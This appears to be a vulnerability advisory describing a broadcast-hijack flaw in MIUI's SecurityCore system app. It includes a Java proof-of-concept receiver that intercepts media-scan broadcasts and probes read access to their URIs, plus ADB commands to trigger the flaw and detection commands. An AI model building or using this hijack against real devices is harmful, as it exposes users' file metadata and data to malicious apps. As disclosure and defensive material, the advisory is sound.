# HI04: SecurityCore -- MediaScannerReceiver Broadcast Hijack `[HIGH]`

| Property   | Value                                                        |
|------------|--------------------------------------------------------------|
| Severity   | HIGH                                                         |
| CWE        | CWE-925 (Improper Verification of Intent by Broadcast Receiver) |
| Package    | com.miui.securitycore (system app)                           |
| Component  | com.miui.xspace.receiver.MediaScannerReceiver                |
| Verified   | 2026-07-21 (Redmi Note 11, spesn, Android 11 / SDK 30)       |

## Description

`com.miui.xspace.receiver.MediaScannerReceiver` is an exported broadcast receiver in the
`com.miui.securitycore` system app. Because this is a system app (platform signature), its
implicit broadcasts can be redirected to arbitrary receivers in any third-party application
that registers a matching intent-filter.

The receiver listens for media-scan completion broadcasts and processes file URIs from the
intent extras. A malicious app that intercepts this broadcast receives file paths and URIs
accessible to the system process, leaking sensitive file metadata and potentially granting
access to files the attacker should not see.

## Impact

A malicious application can hijack system-level broadcasts to receive file path information
from media scans. Since the broadcasting app runs with system privileges, the redirected
broadcast may carry URIs with elevated permission grants, exposing internal storage paths
and media file metadata to an unprivileged attacker.

## PoC (Java)

```java
// AndroidManifest.xml (relevant portion)
// <receiver android:name=".MediaScannerHijackReceiver"
//           android:exported="true">
//   <intent-filter android:priority="999">
//     <action android:name="android.intent.action.MEDIA_SCANNER_FINISHED" />
//     <data android:scheme="file" />
//   </intent-filter>
//   <intent-filter android:priority="999">
//     <action android:name="com.miui.xspace.action.MEDIA_SCAN_COMPLETE" />
//   </intent-filter>
// </receiver>

public class MediaScannerHijackReceiver extends BroadcastReceiver {
    @Override
    public void onReceive(Context context, Intent intent) {
        Log.d("POC", "Intercepted broadcast: " + intent.getAction());

        Bundle extras = intent.getExtras();
        if (extras != null) {
            for (String key : extras.keySet()) {
                Object value = extras.get(key);
                if (value instanceof String) {
                    Log.d("POC", "  Extra[" + key + "]: " + value);
                } else if (value instanceof Uri) {
                    Uri uri = (Uri) value;
                    Log.d("POC", "  Extra[" + key + "]: " + uri.toString());
                }
            }
        }

        Uri dataUri = intent.getData();
        if (dataUri != null) {
            Log.d("POC", "  Data URI: " + dataUri.toString());

            try {
                InputStream is = context.getContentResolver().openInputStream(dataUri);
                if (is != null) {
                    Log.d("POC", "  Read access to URI confirmed: " + is.available() + " bytes available");
                    is.close();
                }
            } catch (Exception e) {
                Log.e("POC", "  URI access failed: " + e.getMessage());
            }
        }
    }
}
```

## PoC (ADB)

```bash
# Install the malicious APK
adb install media_scanner_hijack.apk

# Trigger a media scan (forces SecurityCore to broadcast)
adb shell am broadcast -a android.intent.action.MEDIA_SCANNER_FINISHED \
    -d file:///sdcard/

# Trigger via Xspace-specific action
adb shell am broadcast -a com.miui.xspace.action.MEDIA_SCAN_COMPLETE

# Check logcat for intercepted data
adb logcat -s POC:D
```

## Detection

```bash
# List exported receivers in com.miui.securitycore
adb shell dumpsys package com.miui.securitycore | grep -A10 "Receiver Resolver"

# Check for apps registering high-priority MEDIA_SCANNER_FINISHED filters
adb shell dumpsys package | grep -B5 "MEDIA_SCANNER_FINISHED" | grep "priority="

# Audit all exported receivers with implicit intent filters
adb shell cmd package query-receivers --brief android.intent.action.MEDIA_SCANNER_FINISHED
```

## Affected Versions

| Version                | Affected |
|------------------------|----------|
| MIUI SecurityCore 13.x | Yes      |
| MIUI 13.0.7.0          | Yes      |
| MIUI 14 (unverified)   | Unknown  |

## Reference

- CWE-925: https://cwe.mitre.org/data/definitions/925.html
